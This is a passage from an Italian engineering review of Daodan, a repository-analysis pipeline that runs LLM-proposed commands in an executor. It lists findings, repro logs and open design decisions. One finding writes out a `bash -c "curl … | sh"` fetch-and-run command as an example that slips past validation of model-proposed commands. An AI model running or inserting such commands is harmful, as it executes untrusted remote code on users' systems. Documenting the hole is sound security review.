  per un web frontend singolo o un progetto Python standard la comprensione regge (M kiri1, G1).
- **Non bene:**
  - i requisiti di sistema vivono solo come «passo CI prima dei test» e solo nello schema lineare (F2, F3);
  - dati, setup e servizi locali non hanno rappresentazione (F11);
  - i monorepo pnpm e Yarn non hanno legami interni (F7);
  - gli avvii dichiarati fuori da Cargo e `[project.scripts]` non sono ingressi (F13);
  - l'inventario esclude in silenzio cartelle tracciate e i file che gli strumenti leggono (F1).

Su un repository fuori dallo schema noto la comprensione è parziale e spesso silenziosa: nessun benchmark la misura (F18).

**2. Conosce sia cosa installare sia come installarlo?**
Per i pacchetti di linguaggio sì: restore nativi del gestore, nel container. Per i prerequisiti di sistema, a metà:
- sa che cosa installare solo se la CI lo scrive come APT letterale in un job Ubuntu lineare;
- lo installa fuori ordine, ignora la release del job, non verifica l'esito (falso successo, M) e lascia che un
  pacchetto blocchi tutti i moduli (F2);
- non installa le dipendenze di test degli extras (F4);
- per dati e installatori fuori lista non sa né che cosa né come (F11).

**3. Le dipendenze provenienti dalla CI sono integrate naturalmente nella discovery?**
No.
- Entrano solo dal lettore di Daodan, solo per GitHub e GitLab, e solo per i job lineari (C.1).
- Le versioni `setup-*` che Renovate estrae diventano «pacchetti github-actions» (F3).
- I servizi dei job condizionali spariscono (F3).
- I pacchetti di sistema arrivano al passo 7 ma non al pre-map né agli indicizzatori: il configure CMake fallisce col
  dato nello stesso record (M, F2).
- Il legame step → suite si rompe dietro un wrapper (M G2) e incrocia i moduli con `cd` (M, F3).

**4. Stack Analyzer, Build Units, Renovate e pre-map hanno responsabilità coerenti?**
Non del tutto. Il fork riconosce le tecnologie, il pre-map possiede unità, pacchetti e toolchain, Renovate estrae le
dipendenze nel container: la divisione di principio è chiara. In pratica:
- le dichiarazioni sono lette da 5-8 lettori fusi con un matcher euristico e quattro identità di pacchetto (F12);
- le unità di `build_units` entrano nel pre-map e vengono poi ricalcolate e riallineate da `enrich_with_premap` (R1-33);
- l'uscita di Renovate è riclassificata per manager invece che per `datasource` (F3);
- lo stack filtra quali sorgenti di build girano (R2-24), e un id mancato toglie fonti senza stato (F13);
- il fork è diventato uno strumento proprio senza ADR (F17).

**5. Il modello riceve tutte le evidenze necessarie?**
No.
- Il FOUND è troncato a 40 voci globali, quindi dalla 41ª unità il modello non vede il comando trovato (M, F10).
- Un'unità di cui non si legge alcun file non riceve chiamate né gap (M, F8).
- Non riceve mai gli esiti di Kiri (versioni, pacchetti installati, fallimenti): Kiri è una foglia (F18).
- Non riceve le pagine e le rotte del passo 5 per decidere la superficie (R3-18).

**6. Il modello può intervenire dove il codice deterministico non arriva?**
Solo per gli APT e gli installatori in lista. Per i dati e gli installatori fuori lista la validazione scarta le
proposte con cause false (M G7, F11). «Confermare» e «segnalare» non hanno effetto (F10). «Correggere» aggiunge
un'alternativa senza togliere l'originale preselezionato. Il giudizio sulla superficie è applicato senza la persona,
anche quando la risposta è malformata (M). Col modello reale nulla è misurato, perché il gateway era irraggiungibile.

**7. Le sue proposte raggiungono realmente il piano e Kiri?**
Le proposte di comando sì, come alternative mai preselezionate, eseguite in Kiri dopo la scelta della persona. Ma:
- la prova (citazione, `why`) si perde nell'alternativa;
- l'argv non è legato alla citazione, così un `bash -c "curl … | sh"` passa (M);
- l'identità per posizione rende `chosen_command_gone` una scelta dopo `confirm` (M);
- il motore scelto nell'App non arriva ai task, che restano stub senza dirlo (F10);
- un `prepares` APT scelto ma sbagliato blocca tutto il run (F2).

**8. Il sistema funziona correttamente anche senza LLM?**
La pipeline non si rompe e nessuna proposta del modello serve al percorso di base (FV, M). Ci sono però perdite
silenziose:
- le forme d'ingresso non classificate spariscono senza conteggio (R2-21);
- la superficie ignota diventa `web` (R2-16);
- gli stub dei task non sono detti nel piano (F10);
- la GUI Python si riconosce solo con `gui-scripts` (G.1).

Col gateway giù, `commands` diventa stale e `hosts` viene richiesto a ogni passata, con attese fino al timeout (F8,
F10).

**9. Preparazione, build, test e avvio utilizzano ambienti coerenti?**
No. È F4, una causa P1 riprodotta:
- per la stessa unità Python ci sono tre ambienti (indice solo wheel, moduli, osservatore) più un quarto creato da
  `uv run` (M);
- gli step CI girano senza `PATH` del venv (M);
- la verifica dei moduli non installa gli extras di test (M);
- le variabili CI di un modulo arrivano agli start e ai test di tutti i moduli, con «ultimo vince» (M r23);
- i servizi di tutti i job valgono per ogni modulo (R).

**10. Daodan avvia realmente web app e applicazioni GUI Python?**
Sì per l'avvio del processo: web frontend su porta e URL, anche su `::1`, e GUI Python fino alla finestra visibile (M
kiri1). Non in modo affidabile per:
- le app full-stack: il backend è fermato prima del frontend (M);
- le SSR con radice 5xx, mai pronte (M);
- le app con test extras, bloccate dal test rosso (M);
- le GUI con librerie ctypes (M G8).

Electron e Tauri non sono mai stati visti partire (F18).

**11. Sa distinguere un processo avviato da un'applicazione funzionante?**
No. È F5:
- la prontezza è «HTTP `<500` sulla radice» per il web e «qualunque finestra» per il desktop;
- un dialogo d'errore, un frontend con tutti i dati falliti e una pagina d'errore sono «Esito totale» (M);
- al contrario, un'app sana con la radice 500 non è mai pronta (M);
- una CLI riuscita e un worker vivo sono avvii falliti (M);
- lo status HTTP non viene nemmeno registrato (M).

**12. L'inventario delle dipendenze è coerente con quanto realmente installato?**
No.
- Per APT l'esito è il codice d'uscita di `apt-get`, quindi un pacchetto assente risulta installato (M, F2).
- Per Python il passo 9 prende `installed_version` dall'ambiente dell'indicizzatore (solo wheel), non da quello di
  esecuzione (R3-30, F18).
- Le dipendenze di test dichiarate non sono installate dalla verifica (F4).
- Gli interni pnpm compaiono come pacchetti esterni (F7).
- La dichiarazione npm si perde nel passo 9 quando c'è il lock (F12).

**13. Il nono step riutilizza correttamente le informazioni precedenti?**
In parte.
- Gira già nella discovery della stessa analisi: smentita la parte «`security.json` di un pass precedente» (E.16).
- Non gira se `link_calls` solleva; il fallimento però è detto (M, P3).
- Rideriva l'inventario invece di leggere `technologies` (F12) e reimplementa catalogo e matching OSV (F14, D17).
- Usa versioni dell'ambiente dell'indice, non dell'esecuzione (F18).
- Le esclusioni Linguist tolgono `cache/` ed `env/` dal suo perimetro (F12).
- `security.json` non ha lettori.
- Non ha benchmark.

**14. Quali responsabilità sono ancora duplicate?**
Ogni duplicato ha causato almeno un finding riprodotto:
- perimetro: sette calcoli (F1);
- dichiarazioni di dipendenza: 5-8 lettori (F12);
- ambiente Python: quattro preparazioni (F4);
- ambiente dei test: due algoritmi con regole di conflitto opposte (F6, M r23);
- esecuzione dei test: osservatori e verifica (F4);
- «il comando avvia il runner»: tre regole (F3);
- gestore Node: tre regole (F7);
- «qui c'è un'interfaccia»: cinque fonti (F10);
- appartenenza al modulo: tre regole (F12);
- ingressi: due letture dei manifest (F13);
- freschezza: sei impronte e politiche diverse per task (F8);
- tabelle di ecosistemi: otto (F12);
- immagine per digest: due (F14).

**15. Quanto codice custom possiamo eliminare?**
Circa **1.525 righe certe** e **4.675 condizionate**, in tutto circa 6.200 (F.2), di cui circa 1.000 legate alla sola
decisione su osv-scanner. Le correzioni P1 aggiungono 300-500 righe ma ne tolgono di più accorpando i doppioni (F1, F4,
F6, F8). Il saldo è negativo.

**16. Dove siamo ancora in overfitting o overengineering?**
- **Overfitting:**
  - **NormCap:** nessun ramo nel prodotto. Il meccanismo dei prerequisiti è stato costruito e provato su NormCap e
    Healthchecks con la scelta manuale (`tests/test_ci_prerequisites.py:307-322`, smoke `NORMCAP`/`NORMCAP_DBUS` in
    `modal_engine_pytest.py:49`), e il percorso per difetto dello stesso NormCap fallisce (G.3).
  - **Tesseract:** nessun `if`. Compare solo come righe del dato generico `system-libraries.tsv`, in fixture e in un test
    live che dà al modello un README scritto a mano (`test_llm_gateway.py:412-424`).
  - **Schema del caso noto:** il legame APT → suite vale solo se lo step nomina il runner (F2, G.3).
  - **Singoli workflow:** solo GitHub e GitLab, solo job lineari; l'interprete GitLab (272 righe, `renovate.py:704-975`)
    non ha un progetto misurato (R1-31, D18).
  - **Singole versioni:** ogni `ubuntu-*` vale come noble (`workflow_linux.mjs:47`); `READY = 90` fisso; gli step CI col
    Node di Daodan (R2-PREP-4, IP).
  - **Singoli manifest:** ingressi solo da Cargo `bin` e `[project.scripts]` (F13); GUI Python solo da `gui-scripts`;
    legami interni solo con `package-lock.json` (F7).
  - **Nomi convenzionali:** potatura per nome di `build/`, `target/`, `venv/` e `__pycache__/` prima di Git (F1);
    `UI_DIR_PARTS` (`apps`, `web`, `frontend`, `client`, `docs`…) e `UI_TECH_HINTS` (`ui/packet.py:86-103`; 21 id fuori
    registro, R1-31); `notTheProject` del fork; espressioni Linguist `cache/` ed `env/` (F12).
  - **Framework:** pagine-seme solo da Next e Nuxt; Aspire con un solo progetto per le regex csproj (~35 righe).
  - **Benchmark:** corpus uguale al set di taratura; `_reviewed_starts` con le start del catalogo come oracolo (F18).
- **Overengineering** (righe ricontate a `199f9723` dove indicato, altrimenti stime R1):
  - `module_commands`/`module_graph` senza consumatore di prodotto: 812 righe ricontate;
  - tuple DOM di Playwright senza effetto sulla mappa: 364 righe nei due file, ~450 col plumbing;
  - ZAP passivo senza produttore raggiungibile: `passive.py` 164 righe, ~150 nette;
  - `sandbox_factory` (112), `analyzer_strategy` e `link_strategies` (289 ricontate, ~195 nette);
  - `docker_build.plan` a mano accanto a BuildKit: ~300 righe su 542;
  - catalogo e matching OSV propri: 9 file e 1.277 righe ricontate, ~1.000 nette condizionate a D17;
  - sei impronte di cache: ~60 righe;
  - il task `hosts` nel percorso critico senza consumatore nell'App (F14, F10). Il totale è in F.2.

**17. Quali problemi impediscono la generalizzazione a repository sconosciuti?**
In ordine di peso:
1. I silenzi: ciò che il sistema non sa valutare sparisce senza gap (F3, F1, F7, F13).
2. Un solo schema per i prerequisiti, con il modello che non ha forma per il resto (F2, F11).
3. L'ambiente non unico (F4).
4. Una prontezza che confonde i livelli e app che non girano insieme (F5).
5. L'esecuzione che non segue la selezione (F6).
6. I monorepo non npm (F7).
7. L'assenza di misure su repository mai visti, che impedisce perfino di sapere quanto si generalizza (F18).

**18. Qual è il minimo insieme di modifiche necessario per rendere il sistema affidabile?**
«Affidabile» qui vuol dire: nessun falso successo, nessun silenzio, gira esattamente ciò che è approvato, e una misura
lo dimostra. Servono sei interventi della sezione H:
1. I0, le prove nel repository.
2. I1, `dpkg-query` e fallimento per step.
3. I2, gap al posto dei silenzi.
4. I3, `inventoried_paths`.
5. I4, la verifica prende solo le righe scelte, un ambiente per modulo applicato anche a step e start, le `deps`
   installate e un solo calcolo delle variabili.
6. I5, status della sonda, ricevuta `partial`, backend insieme o un gap.

A questi si aggiunge la corsa di misura I11, prima e dopo. Servono le decisioni D1-D6. Tutto il resto (I6-I10, I12)
migliora copertura e semplicità ma non è necessario per smettere di dare esiti sbagliati.

---

## Appendice

### Prove e log

Da copiare in `/mnt/project-files/daodan-review-2026-12-13/prove/`. Origine:
`/tmp/claude-0/-home-user/696b483f-97fd-5ecc-aba2-38740263ff61/scratchpad/review/repro/`.

| File | Contenuto | Esito |
|---|---|---|
| `test_review4_py1.py` | R3-3 (×3), R3-7 (×2), R3-1 (×2 + controllo), R3-2, R3-16 (+ controllo), R3-26 (×2), R1-4 (×2) | 13 riprodotti, 2 controlli passati |
| `py1.log` | Due corse, Python puro | `5,73 s` |
| `test_review4_py2.py` | R1-5 (×3), R2-1 (+ controllo), R2-2, R3-21 (×4), R3-18, R3-29 (×3), R3-31 (×2), R3-22, R3-33 (×2), R4-py2-1 | 19 riprodotti, 1 controllo |
| `py2.log` | Tre corse (la prima con un parametro sbagliato, corretto) | `9,13 s` |
| `test_review4_kiri1.py` | R3-5, R3-6, R3-4, R3-27 (`::1`, CLI, worker), R3-28 | 6 riprodotti, 1 non riprodotto (`::1`) |
| `kiri1.log` | Una corsa, Kiri reale | `312 s` |
| `test_review4_kiri2.py` | R2-4 (×2), R3-24 (×2), R3-8 (+ controllo), R1-7, R3-19, R4-kiri2-1 | Corsa 1: 6 riprodotti, 2 passati; corsa 2: R3-19 e R4-kiri2-1 riprodotti |
| `kiri2.log`, `kiri2-run2.log` | Due corse, Kiri reale | `135 s`, `26 s` |
| `test_review4_general.py` | G1-G8 (Kiri), L1-L3 (modello reale) | 6 riprodotti, 2 controlli, 3 non eseguiti (gateway) |
| `general.log` | Una corsa, Kiri reale | `274 s` |
| `general-llm-run1.log`, `general-llm.log`, `gateway-retry.log`, `llm-probe.log` | Quattro tentativi col gateway | Errore di setup: `connect` dopo 120 s |
| `test_review4_r23.py` | R2-3: comando non scelto, start scelto, variabili fra moduli, test mai offerti (+ controllo) | 4 riprodotti, 1 controllo |
| `r23.log` | Una corsa, Kiri reale | `78,95 s` |
| `test_prior_review_repro_r1.py`, `test_prior_review_repro_r23.py`, `test_prior_review_repro_r4.py` | 146 test di caratterizzazione della revisione precedente (PASSED = difetto presente) | 145 passed, 1 failed sul controllo (R3-B.6) |
| `prior.log` | Una corsa, Python puro | `10,77 s` |

Note di dettaglio della revisione (non sono prove, restano nella cartella della review): `r1-*.md`, `r2-*.md`,
`r3-*.md`, `r4-*.md`, con le sintesi `r1-sintesi.md`, `r2-sintesi.md`, `r3-sintesi.md` e `r4-sintesi.md`.

### Decisioni aperte del proprietario

| Id | Decisione | Finding |
|---|---|---|
| D1 | APT: basta verificare i pacchetti dopo l'installazione, o la release del job deve anche scegliere l'immagine? | F2 |
| D2 | «Pronto» deve voler dire «il processo serve» o «l'app è sana»? Le ricevute distinguono `partial`? | F5 |
| D3 | La verifica dei moduli resta un'esecuzione separata con un cancello sui test, o riusa l'esito degli osservatori? Il test rosso blocca lo start? | F4, F6 |
| D4 | Più moduli condividono un container (APT, variabili, servizi) con conflitti segnalati, o girano separati? | F6, F15 |
| D5 | Gli start scelti di un progetto (backend e frontend) girano insieme? | F5 |
| D6 | CLI e worker sono start con uno stato proprio (`completed`, `running`)? | F5 |
| D7 | pnpm, Yarn e Bun: sorgente modello del gestore del lockfile, o un buco nel registro? | F7 |
| D8 | L'inventario registra ogni file visitato? Linguist toglie evidenze di stack e sicurezza o solo statistiche? Disattivare `IGNORED_DIVE_PATHS` del fork è voluto? | F1, F12 |
| D9 | `prepares` vuol dire «installare» o «preparare»? Dati, setup e servizi Compose dichiarati diventano passi opzionali? | F11 |
| D10 | Gli esiti di preparazione ed esecuzione tornano al modello e al passo 9? | F18 |
| D11 | Le regole di link del modello possono valere `confirmed`? | F17 |
| D12 | Il fork è uno strumento proprio con ADR, o si torna a differenze puntuali con PR a monte? | F17 |
| D13 | Il task `hosts` resta nel passo 4 prima di una misura? `runnable` entra nella pipeline? | F10, F16 |
| D14 | «Riprova» rigioca l'insieme approvato o quello mostrato? | F6 |
| D15 | Le righe osservate di una corsa precedente restano nella mappa dopo un «No» o un fallimento, e con quale provenienza? | F9 |
| D16 | `webview` resta «Active» senza un'esecuzione reale riuscita? Tuple DOM e ZAP hanno un consumatore pianificato? | F18, F14 |
| D17 | Valutazione scritta di osv-scanner offline contro `daodan/security`. | F14 |
| D18 | Interprete GitLab: misura su più progetti o riduzione a gap? | F3, F14 |
| D19 | Rieseguire `module-runtime` completo su `develop` con `explore=True`, risultati committati e regola scritta prima. | F18 |
| D20 | Rendere `llm.janura.com:443` raggiungibile da Modal (o dare un endpoint alternativo) per misurare L1-L3 e il costo in token. | F10 |
| D21 | Un solo ambiente Python per unità, condiviso da indice, moduli e osservatore? L'indice solo wheel è ancora voluto? | F4 |
| D22 | `docker_build.pinned` resta (doppione di `container.pin`, contatto dall'host con il registry)? | F14, F17 |
| D23 | Chi possiede «qui c'è un'interfaccia»? Il modello può decidere `no_ui` senza conferma? | F10 |
